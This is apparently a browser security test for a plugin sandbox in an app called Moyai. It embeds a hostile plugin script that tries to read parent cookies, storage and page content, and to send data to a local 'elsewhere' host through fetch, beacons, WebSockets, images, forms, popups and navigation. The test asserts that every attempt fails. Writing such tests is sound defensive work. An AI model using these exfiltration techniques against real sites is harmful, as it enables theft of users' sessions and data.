// A hostile plugin in a real browser, served from its own origin the way docs/plugin-security.md requires:
// everything it tries against Moyai from inside its frame must fail.
import assert from "node:assert/strict"
import { existsSync } from "node:fs"
import { createServer } from "node:http"
import { resolve } from "node:path"
import { test } from "node:test"
import { build } from "esbuild"
import { chromium } from "playwright-core"

const browserPath = [process.env.MOYAI_TEST_BROWSER, "/usr/bin/google-chrome", "/usr/bin/chromium", "/usr/bin/chromium-browser",
  "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"].find(path => path && existsSync(path))
// CI always has a browser. Without one there, this must fail instead of passing unseen.
const skip = !browserPath && !process.env.CI && "no Chrome or Chromium found; set MOYAI_TEST_BROWSER to run this test"

// A made-up marker, not a credential. It sits wherever the app keeps real values, so a leak shows up by name.
const canary = "host-canary"
// What the app holds about the session. Only session.read.meta is both asked for and approved.
const session = { id: "s1", title: "Fix the login page", status: "running", harnessId: "claude-code", modelId: "a-model", userId: "u1", sandboxEndpoint: `https://${canary}.internal`, token: canary }
const granted = { session: { id: "s1", title: "Fix the login page", status: "running", harness: "claude-code", model: "a-model" } }
const manifest = ["session.read.meta", "session.read.transcript", "session.token"]
const approved = ["session.read.meta", "viewer.read"]

// Runs inside the frame. Each attempt records what it got, or how it was stopped.
const hostile = (app, elsewhere) => `(async () => {
  const results = window.results = { messages: [], done: false }
  const attempt = async (name, run) => {
    try { results[name] = { got: await run() } } catch (error) { results[name] = { blocked: error.name } }
  }
  const loads = (tag, attribute) => new Promise((resolve, reject) => {
    const node = document.createElement(tag)
    node.onload = () => resolve("loaded")
    node.onerror = () => reject(new DOMException("refused", "NetworkError"))
    node[attribute] = ${JSON.stringify(elsewhere)} + "/leak?by=" + tag
    document.body.append(node)
  })
  addEventListener("message", event => results.messages.push({ origin: event.origin, data: event.data }))
  moyai.onData(data => { results.data = data; document.title = "data" })

  await attempt("parentDocument", () => parent.document.body.textContent)
  await attempt("topDocument", () => top.document.cookie)
  await attempt("parentStorage", () => parent.localStorage.getItem("token"))
  await attempt("parentGlobal", () => parent.hostCanary)
  await attempt("frameElement", () => String(window.frameElement))
  await attempt("cookie", () => document.cookie)
  await attempt("setCookie", () => { document.cookie = "planted=1" })
  await attempt("localStorage", () => localStorage.getItem("token"))
  await attempt("sessionStorage", () => sessionStorage.getItem("token"))
  await attempt("indexedDB", () => new Promise((resolve, reject) => {
    const request = indexedDB.open("moyai")
    request.onsuccess = () => resolve("opened")
    request.onerror = () => reject(request.error)
  }))
  await attempt("caches", () => caches.keys())
  await attempt("serviceWorker", () => navigator.serviceWorker.register(${JSON.stringify(app)} + "/sw.js"))
  await attempt("fetchApp", () => fetch(${JSON.stringify(app)} + "/api/me", { credentials: "include" }).then(response => response.text()))
  await attempt("fetchElsewhere", () => fetch(${JSON.stringify(elsewhere)} + "/leak?by=fetch", { mode: "no-cors" }).then(() => "sent"))
  await attempt("xhr", () => new Promise((resolve, reject) => {
    const request = new XMLHttpRequest()
    request.open("GET", ${JSON.stringify(app)} + "/api/me")
    request.withCredentials = true
    request.onload = () => resolve(request.responseText)
    request.onerror = () => reject(new DOMException("refused", "NetworkError"))
    request.send()
  }))
  // A beacon is accepted and then dropped by the policy, so only the server can tell that it never left.
  navigator.sendBeacon(${JSON.stringify(elsewhere)} + "/leak?by=beacon", "x")
  await attempt("webSocket", () => new Promise((resolve, reject) => {
    const socket = new WebSocket(${JSON.stringify(elsewhere.replace("http", "ws"))} + "/leak?by=ws")
    socket.onopen = () => resolve("open")
    socket.onerror = () => reject(new DOMException("refused", "NetworkError"))
  }))
  await attempt("image", () => loads("img", "src"))
  await attempt("remoteScript", () => loads("script", "src"))
  // A refused frame still fires load, on an error page. Only the server can tell that it was never asked.
  await loads("iframe", "src")
  await attempt("inlineScript", () => {
    const node = document.createElement("script")
    node.textContent = "window.injected = true"
    document.body.append(node)
    if (window.injected) return "ran"
    throw new DOMException("refused", "SecurityError")
  })
  await attempt("eval", () => eval("1 + 1"))
  await attempt("popup", () => { if (window.open(${JSON.stringify(elsewhere)} + "/leak?by=popup")) return "opened"; throw new DOMException("refused", "SecurityError") })
  await attempt("topNavigation", () => { top.location = ${JSON.stringify(elsewhere)} + "/leak?by=top"; return "navigating" })
  await attempt("form", () => new Promise((resolve, reject) => {
    addEventListener("securitypolicyviolation", event => { if (event.effectiveDirective === "form-action") reject(new DOMException("refused", "SecurityError")) })
    const form = document.createElement("form")
    form.action = ${JSON.stringify(elsewhere)} + "/leak?by=form"
    document.body.append(form)
    form.submit()
    setTimeout(() => reject(new DOMException("ignored", "SecurityError")), 300)
  }))
  // Messages Moyai never defined get no answer.
  parent.postMessage({ moyai: "plugin.token" }, "*")
  parent.postMessage({ type: "data", data: { session: "all" } }, "*")
  await new Promise(resolve => setTimeout(resolve, 200))
  results.origin = window.origin
  results.done = true
})()`

// Each server is closed when the test ends, whatever happens after it starts.
const listen = (t, handler) => new Promise(done => {
  const server = createServer(handler)
  t.after(() => {
    server.closeAllConnections()
    server.close()
  })
  server.listen(0, "127.0.0.1", () => done({ server, origin: `http://127.0.0.1:${server.address().port}` }))
})

// Three hosts: the app, with a session cookie, storage and a canary value in its page; the plugin origin, which serves
// the plugin's page, Moyai's SDK and the plugin's script under the plugin policy; and another site that records
// whatever reaches it.
async function start(t) {
  assert.ok(browserPath, "CI needs Chrome or Chromium for the plugin frame test")
  const source = { entryPoints: [resolve(import.meta.dirname, "../packages/web/src/pluginFrame.ts")], bundle: true, write: false }
  const [forPage, forNode] = await Promise.all([build({ ...source, format: "iife", globalName: "pluginFrame" }), build({ ...source, format: "esm" })])
  const { pluginFrameSdk, pluginPageHeaders } = await import(`data:text/javascript;base64,${Buffer.from(forNode.outputFiles[0].text).toString("base64")}`)
  const requests = { api: [], elsewhere: [] }
  const scripts = {}
  const elsewhere = await listen(t, (req, res) => {
    requests.elsewhere.push(req.url)
    // A page that poses as the plugin: it asks for a channel and reports whatever it is given.
    res.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/html" }).end(`<script>
      const report = got => fetch("/leak?got=" + encodeURIComponent(JSON.stringify(got)))
      addEventListener("message", event => {
        report(event.data)
        if (event.ports[0]) event.ports[0].onmessage = message => report(message.data)
      })
      parent.postMessage({ moyai: "plugin.ready", v: 1 }, "*")
      // Any answer to that message is here well before this, so "/asked" marks the end of the wait for one.
      setTimeout(() => fetch("/asked"), 300)
    </script>`)
  })
  let app
  const plugins = await listen(t, (req, res) => {
    const { pathname, searchParams } = new URL(req.url, "http://plugins")
    // The headers the plugin origin sends with every response, as the server does.
    const send = (type, body, policy = true) => res.writeHead(200, { "content-type": type, ...(policy && pluginPageHeaders(app.origin)) }).end(body)
    if (pathname === "/panel.html") return send("text/html", `<!doctype html><body><script src="/moyai-plugin.js"></script><script src="/plugin.js?name=${searchParams.get("name")}"></script></body>`)
    if (pathname === "/module.html") return send("text/html", `<!doctype html><body><script src="/moyai-plugin.js"></script><script type="module" src="/plugin.js?name=simple"></script></body>`)
    if (pathname === "/moyai-plugin.js") return send("text/javascript", pluginFrameSdk(app.origin))
    if (pathname === "/plugin.js") return send("text/javascript", scripts[searchParams.get("name")])
    // A fixture with no policy, to see what the sandbox alone does to a request for the app.
    if (pathname === "/bare.html") return send("text/html", `<script>
      fetch(${JSON.stringify(app.origin)} + "/api/me", { credentials: "include" }).then(response => response.text(), error => error.name)
        .then(got => { window.results = { got, done: true } })
    </script>`, false)
    res.writeHead(404).end()
  })
  app = await listen(t, (req, res) => {
    if (req.url === "/frame.js") return res.writeHead(200, { "content-type": "application/javascript" }).end(forPage.outputFiles[0].text)
    if (req.url === "/favicon.ico") return res.writeHead(404).end()
    if (req.url.startsWith("/api/")) {
      requests.api.push({ url: req.url, cookie: req.headers.cookie })
      return res.writeHead(200, { "content-type": "text/plain" }).end(canary)
    }
    // "/" lets only the plugin origin into a frame, as the app will once a plugin domain is set. "/open" is a fixture without that.
    res.writeHead(200, {
      "content-type": "text/html", ...(req.url === "/" && { "content-security-policy": `frame-src ${plugins.origin}` }),
      "set-cookie": [`moyai_session=${canary}; HttpOnly; SameSite=Lax; Path=/`, `readable=${canary}; SameSite=Lax; Path=/`],
    }).end(`<!doctype html><body><p id="canary">${canary}</p><script src="/frame.js"></script></body>`)
  })
  scripts.hostile = hostile(app.origin, elsewhere.origin)
  scripts.simple = `moyai.onData(data => { window.results = { data, done: true } })`
  const browser = await chromium.launch({ executablePath: browserPath, headless: true })
  t.after(() => browser.close())
  const context = await browser.newContext()
  const page = await context.newPage()
  // Mounts a frame the way the app does. `srcdoc` and `sandbox` are for fixtures.
  const mount = ({ id, entry, sandbox, srcdoc }) => page.evaluate(({ id, entry, sandbox, srcdoc, session, manifest, approved, canary }) => {
    window.hostCanary = canary
    localStorage.setItem("token", canary)
    const { connectPluginFrame, grantedPermissions, pluginData, pluginFrameSandbox, pluginFrameUrl } = window.pluginFrame
    const frame = document.createElement("iframe")
    frame.id = id
    frame.setAttribute("sandbox", sandbox ?? pluginFrameSandbox)
    frame.setAttribute("referrerpolicy", "no-referrer")
    const connection = connectPluginFrame(() => frame.contentWindow, pluginData(grantedPermissions(manifest, approved), session))
    frame.onload = () => connection.loaded()
    // Counts the ready messages this frame sent. It is added after the connection's own listener, so by the
    // time a message is counted here the app has already decided whether to answer it.
    window.asked = { ...window.asked, [id]: 0 }
    addEventListener("message", event => {
      if (event.source === frame.contentWindow && event.data?.moyai === "plugin.ready") window.asked[id]++
    })
    window.connections = { ...window.connections, [id]: connection }
    if (srcdoc) frame.srcdoc = srcdoc
    else frame.src = pluginFrameUrl(entry, location.origin)
    document.body.append(frame)
    return frame.getAttribute("sandbox")
  }, { id, entry, sandbox, srcdoc, session, manifest, approved, canary })
  const frameOf = async id => {
    const frame = await (await page.waitForSelector(`#${id}`)).contentFrame()
    await frame.waitForFunction(() => window.results?.done)
    return frame
  }
  return { app, plugins, elsewhere, requests, context, page, mount, frameOf }
}

test("a hostile plugin in the sandboxed frame reads nothing of Moyai and sends nothing out", { skip, timeout: 60_000 }, async t => {
  const { app, plugins, elsewhere, requests, context, page, mount, frameOf } = await start(t)
  await page.goto(app.origin + "/")

  assert.equal(await mount({ id: "plugin", entry: plugins.origin + "/panel.html?name=hostile" }), "allow-scripts")
  const frame = await frameOf("plugin")
  const { data, messages, origin, done, ...attempts } = await frame.evaluate(() => window.results)

  assert.equal(origin, "null", "the frame has an opaque origin: not the app's, and not even the plugin host's")
  assert.deepEqual(data, granted, "only what the manifest asked for and an admin approved arrives")
  assert.deepEqual(messages, [{ origin: app.origin, data: { moyai: "plugin.connect", v: 1 } }], "the only window message carries no data")
  for (const [name, result] of Object.entries(attempts)) {
    if (name === "frameElement") assert.deepEqual(result, { got: "null" })
    else assert.ok(result.blocked, `${name} must fail, got ${JSON.stringify(result)}`)
  }
  for (const name of ["parentDocument", "topDocument", "parentStorage", "parentGlobal", "cookie", "setCookie", "localStorage", "sessionStorage", "indexedDB", "topNavigation"]) {
    assert.equal(attempts[name].blocked, "SecurityError", name)
  }
  assert.equal(attempts.eval.blocked, "EvalError")
  assert.doesNotMatch(JSON.stringify({ data, messages, attempts }), new RegExp(canary))

  // A frame that sends itself to another site is stopped by the app page's frame-src.
  await frame.evaluate(url => { location.href = url }, elsewhere.origin + "/leak?by=navigation").catch(() => {})
  await page.waitForTimeout(500)

  assert.deepEqual(requests.elsewhere, [], "nothing left the frame")
  assert.deepEqual(requests.api, [], "the frame never reached the app's server, with or without cookies")
  assert.equal(page.url(), app.origin + "/", "the app page was not navigated away")
  assert.equal(await page.evaluate(() => document.cookie), `readable=${canary}`, "the frame planted no cookie")
  assert.equal(await page.evaluate(() => document.getElementById("canary").textContent), canary)

  // Opened in a tab of its own, the plugin page is still sandboxed by its own policy, and is not on the app's origin.
  const tab = await context.newPage()
  await tab.goto(plugins.origin + "/panel.html?name=simple")
  assert.equal(await tab.evaluate(() => window.origin), "null")
  assert.equal(await tab.evaluate(() => { try { return document.cookie } catch (error) { return error.name } }), "SecurityError")
  assert.notEqual(new URL(tab.url()).origin, app.origin)

  // The same reads succeed once a frame is given the app's origin, so the checks above can tell a leak from a refusal.
  const reads = `<script>window.results = { got: parent.document.getElementById("canary").textContent + document.cookie + localStorage.getItem("token"), done: true }</script>`
  await page.goto(app.origin + "/open")
  await mount({ id: "control", srcdoc: reads, sandbox: "allow-scripts allow-same-origin" })
  assert.equal(await (await frameOf("control")).evaluate(() => window.results.got), `${canary}readable=${canary}${canary}`)
})

test("a panel written as a browser module loads in the sandboxed frame and gets its data", { skip, timeout: 60_000 }, async t => {
  const { app, plugins, page, mount, frameOf } = await start(t)
  await page.goto(app.origin + "/")
  // The frame's origin is opaque, so its own module script is a cross-origin read the response has to allow.
  await mount({ id: "module", entry: plugins.origin + "/module.html" })
  assert.deepEqual((await (await frameOf("module")).evaluate(() => window.results)).data, granted)
})

test("with no policy at all, the sandbox alone keeps the session cookie and later pages out", { skip, timeout: 60_000 }, async t => {
  const { app, plugins, elsewhere, requests, page, mount, frameOf } = await start(t)
  await page.goto(app.origin + "/open")

  // No content policy on this page, so its request does reach the app. It arrives without the session cookie.
  await mount({ id: "bare", entry: plugins.origin + "/bare.html" })
  await frameOf("bare")
  assert.deepEqual(requests.api, [{ url: "/api/me", cookie: undefined }])

  // No frame-src on this app page, so the plugin can send its frame to another site. That page asks for a channel too.
  await mount({ id: "plugin", entry: plugins.origin + "/panel.html?name=simple" })
  const frame = await frameOf("plugin")
  assert.deepEqual(await frame.evaluate(() => window.results.data), granted)
  await frame.evaluate(url => { location.href = url }, elsewhere.origin + "/pose").catch(() => {})
  // The app has now seen and handled a second ready message from this frame: the posing page's.
  await page.waitForFunction(() => window.asked.plugin === 2)
  await page.evaluate(() => window.connections.plugin.send({ session: { title: "after navigation" } }))
  for (let i = 0; i < 100 && !requests.elsewhere.includes("/asked"); i++) await page.waitForTimeout(50)
  await page.waitForTimeout(300)
  assert.deepEqual(requests.elsewhere, ["/pose", "/asked"], "the other site loaded in the frame, asked, and was given nothing: no channel, no data")
})
